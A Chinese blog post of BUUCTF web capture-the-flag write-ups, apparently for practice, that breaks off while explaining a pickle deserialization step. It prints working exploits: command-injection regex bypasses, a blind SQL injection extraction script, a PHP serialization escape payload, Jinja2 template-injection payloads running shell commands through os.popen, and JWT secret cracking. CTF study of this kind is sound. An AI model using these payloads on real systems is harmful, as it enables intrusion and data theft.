---
title: "BUU刷题记录"
category: "笔记"
date: "2024-05-30T03:42:00+08:00"
slug: "buu-writeups"
excerpt: "BUUCTF Web 方向刷题记录合集，整理多道题目的解题思路、脚本与结果截图。"
tags: ["CTF","BUUCTF","刷题"]
series: "CTF 刷题记录"
seriesOrder: 1
featured: true
featuredOrder: 1
image: "/assets/template/cover-library.jpg"
cardPosition: "50% 50%"
---

## \[FBCTF2019\]RCEService 1

### 考点：%0a绕过

![](/assets/legacy/625b040da12b.webp)

打开之后他给我们提示了json,不妨直接尝试注入

```
?cmd={"cmd":"ls"}
```

可以发现他给我们了回显

![](/assets/legacy/7e0ce1ae06c3.webp)

那么接着尝试输入

```
?cmd={"cmd":"ls /"}
```

发现报错了，显然是有特殊符号被ban了，在网上找到了一篇文章看到了这道题目的源码

```php
<?php

putenv('PATH=/home/rceservice/jail');

if (isset($_REQUEST['cmd'])) {
  $json = $_REQUEST['cmd'];

  if (!is_string($json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } elseif (preg_match('/^.*(alias|bg|bind|break|builtin|case|cd|command|compgen|complete|continue|declare|dirs|disown|echo|enable|eval|exec|exit|export|fc|fg|getopts|hash|help|history|if|jobs|kill|let|local|logout|popd|printf|pushd|pwd|read|readonly|return|set|shift|shopt|source|suspend|test|times|trap|type|typeset|ulimit|umask|unalias|unset|until|wait|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } else {
    echo 'Attempting to run command:<br/>';
    $cmd = json_decode($json, true)['cmd'];
    if ($cmd !== NULL) {
      system($cmd);
    } else {
      echo 'Invalid input';
    }
    echo '<br/><br/>';
  }
}

?>
```

这里有两种办法

#### 法1

可以看到是preg\_match()函数进行的过滤，但是题目中没有换行匹配，所以我们可以使用%0a绕过过滤
经过查询可以得到flag的路径为/bin/home/rceservice/flag
但是直接用cat 指令是没办法输出结果的，但是在/bin目录下看到了cat，所以说应该是题目的环境变量被改掉了，那么我们只能通过/bin/cat去调用cat再去输出
最后的payload为：

```
?cmd={%0A"cmd":"/bin/cat /home/rceservice/flag"%0A}
```

#### 法二

利用回溯的方法直接进行查找
直接上脚本

```python
import requests

payload = '{"cmd":"/bin/cat /home/rceservice/flag ","nayi":"' + "a" * (1000000) + '"}'  # 超过一百万，这里写一千万不会出结果。

res = requests.post("http://14cc40ec-3eb1-4549-b1a8-d369d671b411.node5.buuoj.cn:81/", data={"cmd": payload})
print(res.text)
```

![](/assets/legacy/5368ca1eaf67.webp)

最后得到flag

## \[WUSTCTF2020\]颜值成绩查询1

### 考点：bool盲注

通过题目名称我们不难猜到是sql注入，尝试注入后发现，注入1的时候回显是下图

![](/assets/legacy/78660cfe3e33.webp)

注入0的时候回显

![](/assets/legacy/fc83b4ecb0a6.webp)

注入2-5的时候是有会显的，但是是乱码

![](/assets/legacy/c6aeffb66a64.webp)

通过注入1 or 1=1--+，发现没有报错，所以猜测是盲注类型的题目

![](/assets/legacy/680233b59123.webp)

直接上脚本

```python
import requests

target = "http://385f0412-76de-4019-bb5f-4dddc19151a4.node5.buuoj.cn:81/"

def getDataBase():          #获取数据库名
    database_name = ""
    for i in range(1,1000):     #注意是从1开始，substr函数从第一个字符开始截取
        low = 32
        high = 127
        mid = (low+high)//2
        while low < high:       #二分法
            params={
                "stunum":"0^(ascii(substr((select(database())),"+str(i)+",1))>"+str(mid)+")" #注意select(database())要用()包裹起来
            }
            r = requests.get(url=target,params=params)
            if "admin" in r.text:      #为真时说明该字符在ascii表后面一半
                low = mid+1
            else:
                high = mid
            mid = (low+high)//2
        if low <= 32 or high >= 127:    #判断结束，退出循环
            break
        database_name += chr(mid)   #将ascii码转换为字符
    print("数据库名：" + database_name)

def getTable():     #获取表名
    column_name=""
    for i in range(1,1000):
        low = 32
        high = 127
        mid = (low+high)//2
        while low<high:
            params = {
                "stunum": "0^(ascii(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema='ctf')),"+str(i)+",1))>"+str(mid)+")"
            }
            r = requests.get(url=target,params=params)
            if "admin" in r.text:
                low = mid + 1
            else:
                high = mid
            mid = (low+high)//2
        if low <= 32 or high >= 127:
            break
        column_name += chr(mid)
    print("表名为："+column_name)

def getColumn():        #获取列名
    column_name = ""
    for i in range(1,250):
        low = 32
        high = 127
        mid = (low+high)//2
        while low < high:
            params = {
                "stunum": "0^(ascii(substr((select(group_concat(column_name))from(information_schema.columns)where(table_name='flag')),"+str(i)+",1))>"+str(mid)+")"
            }
            r = requests.get(url=target, params=params)
            if 'admin' in r.text:
                low = mid + 1
            else:
                high = mid
            mid = (low + high) // 2
        if low <= 32 or high >= 127:
            break
        column_name += chr(mid)
    print("列名为：" + column_name)

def getFlag():
    flag = ""
    for i in range(1,1000):
        low = 32
        high = 127
        mid = (low+high)//2
        while low < high:
            params = {
                "stunum" : "0^(ascii(substr((select(group_concat(value))from(flag)),"+str(i)+",1))>"+str(mid)+")"
            }
            r = requests.get(url=target, params=params)
            if 'admin' in r.text:
                low = mid + 1
            else:
                high = mid
            mid = (low+high)//2
        if low <= 32 or high >= 127:
            break
        flag += chr(mid)
    print("flag:" + flag)

getDataBase()
getTable()
getColumn()
getFlag()
```

![](/assets/legacy/f68c4ea6ebf1.webp)

得到flag

## \[0CTF 2016\]piapiapia1

### 考点：代码审计，字符串逃逸

打开之后是一个登录界面，通过dirsearch扫后台可以得到

![](/assets/legacy/c7d46fcf4535.webp)

存在源码泄露，之后代码审计，共泄露了6个源码
首先我们可以从注册和登录界面进行账号注册和登录。

![](/assets/legacy/1790cbf3b19b.webp)

之后对其他代码进行审计，显然config.php是我们最终想要读到的文件，那么我们先看我们从什么路径中可以发现文件读取的漏洞呢

![](/assets/legacy/b3da797db739.webp)

在profile.php中看到了file\_get\_contents这个函数

![](/assets/legacy/e9d8cf8dc2af.webp)

那么我们就需要去构造$profile\['photo'\]的指向是config.php，同时我们可以看到

![](/assets/legacy/0c962b3132e7.webp)

也就是序列化了，之后我们可以在update.php中看到了关于我们传参的数据，很明显我们对于photo的值是没有办法控制的

![](/assets/legacy/ea4ec938d570.webp)

但是可以看到代码最后调用了一个函数，update\_profile，我们在class.php中可以看到这个函数的具体工作流程。

![](/assets/legacy/a1f3dd060c24.webp)

![](/assets/legacy/7299887dc5a7.webp)

发现他对我们的字符串进行了处理同时，进行了替换，但是他的黑名单里面有个where,替换之后变成了hacker。
这样的话我们就可以构造递增的字符串逃逸，通过上面的思路我们要构造的是将photo的值改为config.php，通过顺序我们不难发现是要用nikename这个
参量进行伪造。
但是我们可以发现他是对我们传入的参量有限制的

![](/assets/legacy/a77f6623e33c.webp)

我们要通过nikename进行传参的话用数组就是可以绕过的我们要覆盖的payload为

```
";}s:5:“photo”;s:10:“config.php”;}
```

一共34个字符所以我们要传入34个where

```php
<?php
$a = 'where';
$result = str_repeat($a, 34);
echo $result;
```

最后我们nikename的payload为

![](/assets/legacy/3eb089d88214.webp)

```
nikename[]=wherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewhere";}s:5:"photo";s:10:"config.php";}
```

其他的参量按要求写上就行

![](/assets/legacy/bc3de7f7165f.webp)

可以看到base的加密，解码后得到flag

![](/assets/legacy/7639e3250af1.webp)

## \[MRCTF2020\]套娃1

### 考点：rce，php变量名称传参特性

题目开启之后，通过查看页面源代码可以得到一些代码

![](/assets/legacy/e62ef15a8c39.webp)

这里可以看到要求我们传的参为b\_u\_p\_t但是在代码中被禁用了，这里考到了变量名称的php特性，从php官网可以看到

![](/assets/legacy/9e638d3b64c3.webp)

变量名称解决了之后我们可以看到下方有preg\_match函数，但是是单行匹配所以我们%0a直接绕过

```
第一层payload:?b.u.p.t=23333%0a
```

![](/assets/legacy/09a9704c16f8.webp)

进入第二层

![](/assets/legacy/5cdd71c07173.webp)

有js代码，直接放到控制台里跑

![](/assets/legacy/cc9cba49654d.webp)

随便传入一个值进去就可以看到源码了

```php
 <?php
error_reporting(0);
include 'takeip.php';
ini_set('open_basedir','.');
include 'flag.php';

if(isset($_POST['Merak'])){
    highlight_file(__FILE__);
    die();
}

function change($v){
    $v = base64_decode($v);
    $re = '';
    for($i=0;$i<strlen($v);$i++){
        $re .= chr ( ord ($v[$i]) + $i*2 );
    }
    return $re;
}
echo 'Local access only!'."<br/>";
$ip = getIp();
if($ip!='127.0.0.1')
echo "Sorry,you don't have permission!  Your ip is :".$ip;
if($ip === '127.0.0.1' && file_get_contents($_GET['2333']) === 'todat is a happy day' ){
echo "Your REQUEST is:".change($_GET['file']);
echo file_get_contents(change($_GET['file'])); }
?>
```

这里一共有三层判断，第一层判断ip是否为127.0.0.1 client-ip传入即可
第二层是判断2333文件中的内容是否为todat is a happy day
直接用data伪协议写入，但是要注意url中不能出现空格所以要用%20写入
第三层就是对file的构造我们只需要按照他的编码程序进行反编码即可，就是在原先代码的基础上每个字母位加两个单位

```php
<?php
$v="flag.php";
$re='';
for($i=0;$i<strlen($v);$i++)
{
    $re.=chr(ord($v[$i])-$i*2);
}
$v1=base64_encode($re);
echo $v1;
?>
ZmpdYSZmXGI=
```

最终的payload为

```
?2333=data://text/plain,todat%20is%20a%20happy%20day&file=ZmpdYSZmXGI=
```

![](/assets/legacy/c44e17b9954a.webp)

## \[Zer0pts2020\]Can you guess it?1

### 考点：正则匹配 basename绕过 $\_SERVER\['PHP\_SELF'\]全局变量

![](/assets/legacy/5f3205f93512.webp)

进来之后直接点source查看源代码

```php
<?php
include 'config.php'; // FLAG is defined in config.php

if (preg_match('/config\.php\/*$/i', $_SERVER['PHP_SELF'])) {
  exit("I don't know what you are thinking, but I won't let you read it :)");
}

if (isset($_GET['source'])) {
  highlight_file(basename($_SERVER['PHP_SELF']));
  exit();
}

$secret = bin2hex(random_bytes(64));
if (isset($_POST['guess'])) {
  $guess = (string) $_POST['guess'];
  if (hash_equals($secret, $guess)) {
    $message = 'Congratulations! The flag is: ' . FLAG;
  } else {
    $message = 'Wrong.';
  }
}
?>
```

此时我们着重注意的是

```php
<?php
include 'config.php'; // FLAG is defined in config.php

if (preg_match('/config\.php\/*$/i', $_SERVER['PHP_SELF'])) {
  exit("I don't know what you are thinking, but I won't let you read it :)");
}

if (isset($_GET['source'])) {
  highlight_file(basename($_SERVER['PHP_SELF']));
  exit();
}
```

通过highlight\_file函数去访问config.php，如果想到这里的话我们需要通过两层验证
第一层是preg\_match('/config.php/\*$/i', $\_SERVER\['PHP\_SELF'\])
首先我们先了解一下$\_SERVER\['PHP\_SELF'\]的返回值是什么，
如果url是：[http://xxx/index.php/a.php/a/b/c/d/?a=1](http://xxx/index.php/a.php/a/b/c/d/?a=1) $\_SERVER\['PHP\_SELF'\]的值就是index.php/a.php/a/b/c/d/?a=1
了解完我们给preg\_match提供的变量是什么之后，可以了解到正则匹配的是是否以"config.php"后面跟着任意数量的斜杠（包括没有斜杠的情况）作为结尾，并且这个匹配过程是不区分大小写的。
也就是说我们只要在/config.php/{这里添加任何东西}都可以绕过，因为我们没有以config.php结尾
现在我们如果想调用highlight\_file函数，首先我们有的payload是/config.php/?source
但是这里还有一个函数basename();这里用到的是这个函数的特性举个例子

```php
<?php
$file = $_GET['file'];
echo basename($file);

%ff是不可见字符
http://localhost/?file=%ffindex.php/%ff
//index.php
http://localhost/?file=%ffindex.php
//index.php
http://localhost/?file=index.php%ff
//index.php
http://localhost/?file=index.php/%2b
//+
```

经过fuzz可以得知basename()识别不了一部分不可见字符和中文字符从而达到绕过的作用
也就是说如果我们的payload是/config.php/啊?source此时返回的是config.php
fuzz脚本

```php
<?php
highlight_file(__FILE__);
$filename = 'index.php';
for($i=0; $i<255; $i++){
    $filename = $filename.'/'.chr($i);
    if(basename($filename) === "index.php"){
        echo $i.'<br>';
    }
    $filename = 'index.php';
}
```

因为我们的代码是存放在index.php当中的所以我们要在开头加上/index.php/起到一个函数调用的效果
最终我们的payload为

```
/index.php/config.php/啊?source
```

![](/assets/legacy/183c20bcd426.webp)

得到flag

## \[GYCTF2020\]FlaskApp1

### 考点：非预期，ssti模板注入

![](/assets/legacy/a3542dd3ea67.webp)

打开后我们可以看到提示里面说了失败乃成功之母，那么她既然是加解密的一个程序，加密就不用说了一般不会出错的，呢如果我们传入的解密是非base那么会发生什么

![](/assets/legacy/fef20b86ffb2.webp)

可以看到题目开了debug同时我们可以从中看到题目使用的是flask模板jinja2存在ssti模板注入，那么我们直接注入获取他的源码（注入是先加密后解密）

```
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('app.py','r').read()}}{% endif %}{% endfor %}
```

```python
from flask import Flask, render_template, request, flash, redirect, url_for
from flask_wtf import FlaskForm
from wtforms import StringField, SubmitField
from wtforms.validators import DataRequired
from flask_bootstrap import Bootstrap
import base64

app = Flask(__name__)
app.config['SECRET_KEY'] = 's_e_c_r_e_t_k_e_y'
Bootstrap(app)

class Base64Form(FlaskForm):
    text = StringField('输入文本', validators=[DataRequired()])
    submit = SubmitField('提交')

@app.route('/hint', methods=['GET'])
def hint():
    message = "失败乃成功之母！！"
    return render_template("hint.html", txt=message)

@app.route('/', methods=['POST', 'GET'])
def base64_process(operation):
    form_class = Base64Form
    template_img = "flask.png"
    if operation == 'decode':
        form_class = Base64Form  # In this case, it's the same, but you could differentiate forms if needed.
        template_img = "flask1.png"

    form = form_class()
    if form.validate_on_submit():
        text = form.text.data
        if operation == 'encode':
            result = base64.b64encode(text.encode()).decode()
        else:  # Assuming 'decode' operation
            result = base64.b64decode(text.encode()).decode()
            if waf(result):
                flash("输入包含禁止的关键词！")
                return redirect(url_for(operation))

        flash(f"结果：{result}")
        return redirect(url_for(operation))

    return render_template("index.html", form=form, method=operation.capitalize(), img=template_img)

def waf(input_str):
    black_list = [
        "flag", "os", "system", "popen", "import", "eval", "chr",
        "request", "subprocess", "commands", "socket", "hex",
        "base64", "*", "?"
    ]
    if any(keyword in input_str.lower() for keyword in black_list):
        return True
    return False

@app.route('/<name>', methods=['GET'])
def not_found(name):
    return render_template("404.html", name=name)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
```

可以看到源码中有黑名单,但是他只是一个字符匹配不是正则匹配所以我们绕过的方法有很多，最简单的是我们直接给他进行字符拼接就好了

```
 black_list = [
        "flag", "os", "system", "popen", "import", "eval", "chr",
        "request", "subprocess", "commands", "socket", "hex",
        "base64", "*", "?"
    ]
```

接下来我们尝试读取他的目录

```
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__']['__im'+'port__']('o'+'s').listdir('/')}}{% endif %}{% endfor %}
```

![](/assets/legacy/5046a05ea4fd.webp)

可以看到我们flag就在根目录下，同时知道了文件名，接着我们直接读取就好了。

```
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('/this_is_the_fl'+'ag.txt','r').read()}}{% endif %}{% endfor %}
```

可以得到flag

![](/assets/legacy/3de3883dbee3.webp)

## \[CSCCTF 2019 Qual\]FlaskLight1

### 考点：ssti模板注入，flask框架

![](/assets/legacy/15c109a35e36.webp)

打开之后我们可以在源代码中看到hint尝试注入，因为名字是flasklight，所以猜测是jinja2模板注入
尝试注入

![](/assets/legacy/6acba8953aa4.webp)

ok确认是ssti注入

### 法一 手搓

首先我们先爆出所有的子类，来查看我们可以利用的类

```
{{[].__class__.__base__.__subclasses__()}}
```

```
[<type 'type'>, <type 'weakref'>, <type 'weakcallableproxy'>, <type 'weakproxy'>, <type 'int'>, <type 'basestring'>, <type 'bytearray'>, <type 'list'>, <type 'NoneType'>, <type 'NotImplementedType'>, <type 'traceback'>, <type 'super'>, <type 'xrange'>, <type 'dict'>, <type 'set'>, <type 'slice'>, <type 'staticmethod'>, <type 'complex'>, <type 'float'>, <type 'buffer'>, <type 'long'>, <type 'frozenset'>, <type 'property'>, <type 'memoryview'>, <type 'tuple'>, <type 'enumerate'>, <type 'reversed'>, <type 'code'>, <type 'frame'>, <type 'builtin_function_or_method'>, <type 'instancemethod'>, <type 'function'>, <type 'classobj'>, <type 'dictproxy'>, <type 'generator'>, <type 'getset_descriptor'>, <type 'wrapper_descriptor'>, <type 'instance'>, <type 'ellipsis'>, <type 'member_descriptor'>, <type 'file'>, <type 'PyCapsule'>, <type 'cell'>, <type 'callable-iterator'>, <type 'iterator'>, <type 'sys.long_info'>, <type 'sys.float_info'>, <type 'EncodingMap'>, <type 'fieldnameiterator'>, <type 'formatteriterator'>, <type 'sys.version_info'>, <type 'sys.flags'>, <type 'exceptions.BaseException'>, <type 'module'>, <type 'imp.NullImporter'>, <type 'zipimport.zipimporter'>, <type 'posix.stat_result'>, <type 'posix.statvfs_result'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class '_abcoll.Hashable'>, <type 'classmethod'>, <class '_abcoll.Iterable'>, <class '_abcoll.Sized'>, <class '_abcoll.Container'>, <class '_abcoll.Callable'>, <type 'dict_keys'>, <type 'dict_items'>, <type 'dict_values'>, <class 'site._Printer'>, <class 'site._Helper'>, <type '_sre.SRE_Pattern'>, <type '_sre.SRE_Match'>, <type '_sre.SRE_Scanner'>, <class 'site.Quitter'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'string.Template'>, <class 'string.Formatter'>, <type 'collections.deque'>, <type 'deque_iterator'>, <type 'deque_reverse_iterator'>, <type 'operator.itemgetter'>, <type 'operator.attrgetter'>, <type 'operator.methodcaller'>, <type 'itertools.combinations'>, <type 'itertools.combinations_with_replacement'>, <type 'itertools.cycle'>, <type 'itertools.dropwhile'>, <type 'itertools.takewhile'>, <type 'itertools.islice'>, <type 'itertools.starmap'>, <type 'itertools.imap'>, <type 'itertools.chain'>, <type 'itertools.compress'>, <type 'itertools.ifilter'>, <type 'itertools.ifilterfalse'>, <type 'itertools.count'>, <type 'itertools.izip'>, <type 'itertools.izip_longest'>, <type 'itertools.permutations'>, <type 'itertools.product'>, <type 'itertools.repeat'>, <type 'itertools.groupby'>, <type 'itertools.tee_dataobject'>, <type 'itertools.tee'>, <type 'itertools._grouper'>, <type '_thread._localdummy'>, <type 'thread._local'>, <type 'thread.lock'>, <type 'method_descriptor'>, <class 'markupsafe._MarkupEscapeHelper'>, <type '_io._IOBase'>, <type '_io.IncrementalNewlineDecoder'>, <type '_hashlib.HASH'>, <type '_random.Random'>, <type 'cStringIO.StringO'>, <type 'cStringIO.StringI'>, <type 'cPickle.Unpickler'>, <type 'cPickle.Pickler'>, <type 'functools.partial'>, <type '_ssl._SSLContext'>, <type '_ssl._SSLSocket'>, <class 'socket._closedsocket'>, <type '_socket.socket'>, <class 'socket._socketobject'>, <class 'socket._fileobject'>, <type 'time.struct_time'>, <type 'Struct'>, <class 'urlparse.ResultMixin'>, <class 'contextlib.GeneratorContextManager'>, <class 'contextlib.closing'>, <type '_json.Scanner'>, <type '_json.Encoder'>, <class 'json.decoder.JSONDecoder'>, <class 'json.encoder.JSONEncoder'>, <class 'threading._Verbose'>, <class 'jinja2.utils.MissingType'>, <class 'jinja2.utils.LRUCache'>, <class 'jinja2.utils.Cycler'>, <class 'jinja2.utils.Joiner'>, <class 'jinja2.utils.Namespace'>, <class 'jinja2.bccache.Bucket'>, <class 'jinja2.bccache.BytecodeCache'>, <class 'jinja2.nodes.EvalContext'>, <class 'jinja2.visitor.NodeVisitor'>, <class 'jinja2.nodes.Node'>, <class 'jinja2.idtracking.Symbols'>, <class 'jinja2.compiler.MacroRef'>, <class 'jinja2.compiler.Frame'>, <class 'jinja2.runtime.TemplateReference'>, <class 'numbers.Number'>, <class 'jinja2.runtime.Context'>, <class 'jinja2.runtime.BlockReference'>, <class 'jinja2.runtime.Macro'>, <class 'jinja2.runtime.Undefined'>, <class 'decimal.Decimal'>, <class 'decimal._ContextManager'>, <class 'decimal.Context'>, <class 'decimal._WorkRep'>, <class 'decimal._Log10Memoize'>, <type '_ast.AST'>, <class 'ast.NodeVisitor'>, <class 'jinja2.lexer.Failure'>, <class 'jinja2.lexer.TokenStreamIterator'>, <class 'jinja2.lexer.TokenStream'>, <class 'jinja2.lexer.Lexer'>, <class 'jinja2.parser.Parser'>, <class 'jinja2.environment.Environment'>, <class 'jinja2.environment.Template'>, <class 'jinja2.environment.TemplateModule'>, <class 'jinja2.environment.TemplateExpression'>, <class 'jinja2.environment.TemplateStream'>, <class 'jinja2.loaders.BaseLoader'>, <type 'datetime.date'>, <type 'datetime.timedelta'>, <type 'datetime.time'>, <type 'datetime.tzinfo'>, <class 'logging.LogRecord'>, <class 'logging.Formatter'>, <class 'logging.BufferingFormatter'>, <class 'logging.Filter'>, <class 'logging.Filterer'>, <class 'logging.PlaceHolder'>, <class 'logging.Manager'>, <class 'logging.LoggerAdapter'>, <class 'werkzeug._internal._Missing'>, <class 'werkzeug._internal._DictAccessorProperty'>, <class 'werkzeug.utils.HTMLBuilder'>, <class 'werkzeug.exceptions.Aborter'>, <class 'werkzeug.urls.Href'>, <type 'select.epoll'>, <class 'click._compat._FixupStream'>, <class 'click._compat._AtomicFile'>, <class 'click.utils.LazyFile'>, <class 'click.utils.KeepOpenFile'>, <class 'click.utils.PacifyFlushWrapper'>, <class 'click.parser.Option'>, <class 'click.parser.Argument'>, <class 'click.parser.ParsingState'>, <class 'click.parser.OptionParser'>, <class 'click.types.ParamType'>, <class 'click.formatting.HelpFormatter'>, <class 'click.core.Context'>, <class 'click.core.BaseCommand'>, <class 'click.core.Parameter'>, <class 'werkzeug.serving.WSGIRequestHandler'>, <class 'werkzeug.serving._SSLContext'>, <class 'werkzeug.serving.BaseWSGIServer'>, <class 'werkzeug.datastructures.ImmutableListMixin'>, <class 'werkzeug.datastructures.ImmutableDictMixin'>, <class 'werkzeug.datastructures.UpdateDictMixin'>, <class 'werkzeug.datastructures.ViewItems'>, <class 'werkzeug.datastructures._omd_bucket'>, <class 'werkzeug.datastructures.Headers'>, <class 'werkzeug.datastructures.ImmutableHeadersMixin'>, <class 'werkzeug.datastructures.IfRange'>, <class 'werkzeug.datastructures.Range'>, <class 'werkzeug.datastructures.ContentRange'>, <class 'werkzeug.datastructures.FileStorage'>, <class 'email.LazyImporter'>, <class 'calendar.Calendar'>, <class 'werkzeug.wrappers.accept.AcceptMixin'>, <class 'werkzeug.wrappers.auth.AuthorizationMixin'>, <class 'werkzeug.wrappers.auth.WWWAuthenticateMixin'>, <class 'werkzeug.wsgi.ClosingIterator'>, <class 'werkzeug.wsgi.FileWrapper'>, <class 'werkzeug.wsgi._RangeWrapper'>, <class 'werkzeug.formparser.FormDataParser'>, <class 'werkzeug.formparser.MultiPartParser'>, <class 'werkzeug.wrappers.base_request.BaseRequest'>, <class 'werkzeug.wrappers.base_response.BaseResponse'>, <class 'werkzeug.wrappers.common_descriptors.CommonRequestDescriptorsMixin'>, <class 'werkzeug.wrappers.common_descriptors.CommonResponseDescriptorsMixin'>, <class 'werkzeug.wrappers.etag.ETagRequestMixin'>, <class 'werkzeug.wrappers.etag.ETagResponseMixin'>, <class 'werkzeug.wrappers.cors.CORSRequestMixin'>, <class 'werkzeug.wrappers.cors.CORSResponseMixin'>, <class 'werkzeug.useragents.UserAgentParser'>, <class 'werkzeug.useragents.UserAgent'>, <class 'werkzeug.wrappers.user_agent.UserAgentMixin'>, <class 'werkzeug.wrappers.request.StreamOnlyMixin'>, <class 'werkzeug.wrappers.response.ResponseStream'>, <class 'werkzeug.wrappers.response.ResponseStreamMixin'>, <class 'werkzeug.test._TestCookieHeaders'>, <class 'werkzeug.test._TestCookieResponse'>, <class 'werkzeug.test.EnvironBuilder'>, <class 'werkzeug.test.Client'>, <class 'uuid.UUID'>, <type 'CArgObject'>, <type '_ctypes.CThunkObject'>, <type '_ctypes._CData'>, <type '_ctypes.CField'>, <type '_ctypes.DictRemover'>, <class 'ctypes.CDLL'>, <class 'ctypes.LibraryLoader'>, <class 'subprocess.Popen'>, <class 'itsdangerous._json._CompactJSON'>, <class 'itsdangerous.signer.SigningAlgorithm'>, <class 'itsdangerous.signer.Signer'>, <class 'itsdangerous.serializer.Serializer'>, <class 'itsdangerous.url_safe.URLSafeSerializerMixin'>, <class 'flask._compat._DeprecatedBool'>, <class 'werkzeug.local.Local'>, <class 'werkzeug.local.LocalStack'>, <class 'werkzeug.local.LocalManager'>, <class 'werkzeug.local.LocalProxy'>, <class 'difflib.HtmlDiff'>, <class 'werkzeug.routing.RuleFactory'>, <class 'werkzeug.routing.RuleTemplate'>, <class 'werkzeug.routing.BaseConverter'>, <class 'werkzeug.routing.Map'>, <class 'werkzeug.routing.MapAdapter'>, <class 'flask.signals.Namespace'>, <class 'flask.signals._FakeSignal'>, <class 'flask.helpers.locked_cached_property'>, <class 'flask.helpers._PackageBoundObject'>, <class 'flask.cli.DispatchingApp'>, <class 'flask.cli.ScriptInfo'>, <class 'flask.config.ConfigAttribute'>, <class 'flask.ctx._AppCtxGlobals'>, <class 'flask.ctx.AppContext'>, <class 'flask.ctx.RequestContext'>, <class 'flask.json.tag.JSONTag'>, <class 'flask.json.tag.TaggedJSONSerializer'>, <class 'flask.sessions.SessionInterface'>, <class 'werkzeug.wrappers.json._JSONModule'>, <class 'werkzeug.wrappers.json.JSONMixin'>, <class 'flask.blueprints.BlueprintSetupState'>, <type 'unicodedata.UCD'>, <class 'jinja2.ext.Extension'>, <class 'jinja2.ext._CommentFinder'>, <type 'array.array'>, <type 'method-wrapper'>]
```

经过查询后，可以借助的类<class 'warnings.catch\_warnings'>，没有内置os模块在第59位。<class 'site.\_Printer'> 内含os模块 在第71位，可以借助这些类来执行命令。

```
{{[].__class__.__base__.__subclasses__()[59].__init__['__glo'+'bals__']['__builtins__']['eval']("__import__('os').popen('ls').read()")}}
PS：由于使用['__globals__']会造成500的服务器错误信息，并且当我直接输入search=globals时页面也会500，觉得这里应该是被过滤了，所以这里采用了字符串拼接的形式['__glo'+'bals__']
页面回显：bin boot dev etc flasklight home lib lib64 media mnt opt proc root run sbin srv sys tmp usr var
读取目录flasklight
{{[].__class__.__base__.__subclasses__()[59].__init__['__glo'+'bals__']['__builtins__']['eval']("__import__('os').popen('ls /flasklight').read()")}}
页面回显：app.py coomme_geeeett_youur_flek
cat文件 coomme_geeeett_youur_flek 得到flag
{{[].__class__.__base__.__subclasses__()[59].__init__['__glo'+'bals__']['__builtins__']['eval']("__import__('os').popen('cat /flasklight/coomme_geeeett_youur_flek ').read()")}}
```

### 法二 fenjing一把梭

配置网址

```
https://blog.csdn.net/m0_61155226/article/details/131671131
```

直接无脑连

![](/assets/legacy/24c70012eb1f.webp)

![](/assets/legacy/00a22d54199f.webp)

ls /

![](/assets/legacy/48c5a862a592.webp)

ls /flasklight

![](/assets/legacy/ab54fcba043e.webp)

cat /flasklight/coomme\_geeeett\_youur\_flek

![](/assets/legacy/1f2695f07177.webp)

拿到flag

## \[CISCN2019 华北赛区 Day1 Web2\]ikun1

### 考点：爬虫，前端逻辑审计，session伪造jwt爆破，python反序列化

![](/assets/legacy/b5ce4d179335.webp)

打开之后看到提示告诉我们要买到v6但是前几个页面都没有所以我们需要写一个爬虫脚本找到v6所在位置

```python
import requests
url="http://ce2169e7-9c55-4449-97e5-896764fc9746.node5.buuoj.cn:81/shop?page="
for i in range(0,2000):
    r=requests.get(url+str(i))
    print (url+str(i))
    if 'lv6.png' in r.text:
        print (i)
        break
```

![](/assets/legacy/e0c2dd416f3e.webp)

可以看到在181页找到了v6访问过去

![](/assets/legacy/1a763059e1cd.webp)

直接购买显示的是失败的，接着我们去js代码中找到购买逻辑进行更改

![](/assets/legacy/cf412132b100.webp)

看到这里的折扣给他无线放小就可以了。

![](/assets/legacy/a0203b7fd570.webp)

之后我们可以看到有一个非admin，对于这种登录账号的题目我们的第一个反应是去查看session,是否存在伪造。

![](/assets/legacy/e055ae41f0e9.webp)

显然是存在jwt的，放到程序里面https://www.json.cn/jwt/

![](/assets/legacy/ea0b6547c649.webp)

这里我们缺少一个key，这里我看了其他师傅的wp给的是使用脚本进行爆破。

```
https://github.com/brendan-rius/c-jwt-cracker.git
apt-get install libssl-dev
sudo apt-get update
sudo apt-get install libssl-dev
gcc -I /usr/include/openssl -g -std=gnu99 -O3 -c -o main.o main.c
./jwtcrack eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IjEifQ.8iYM4QgkAw4NpjpP8tEn7MBbZoF-Kj8YRbosz3Qrr-Q
```

![](/assets/legacy/6e4fbb98bf5a.webp)

直接可以得到key的值，我们只需要讲名称改为admin即可

![](/assets/legacy/17552c3ab4d5.webp)

之后将新的session放入就可以跳转页面了

![](/assets/legacy/d080b47130f6.webp)

发现直接点击之后没用，于是我们可以在源代码中发现hint

![](/assets/legacy/af5c8e4dfb03.webp)

我们直接访问之后可以发现下载了个压缩包打开之后可以看到源码

![](/assets/legacy/3475c92b53a9.webp)

最终在admin中发现了python反序列化。

```
pickle提供了一个简单的持久化功能。可以将对象以文件的形式存放在磁盘上。

pickle模块只能在python中使用，python中几乎所有的数据类型（列表，字典，集合，类等）都可以用pickle来序列化，
pickle序列化后的数据，可读性差，人一般无法识别。

p = pickle.loads(urllib.unquote(become))

urllib.unquote:将存入的字典参数编码为URL查询字符串，即转换成以key1 = value1 & key2 = value2的形式
pickle.loads(bytes_object): 从字节对象中读取被封装的对象，并返回
```

我看了师傅们的博客之后的理解就是，我们构建一个类，类里面的\_\_reduce\_\_python魔术方法会在该类被反序列化的时候会被调用

```
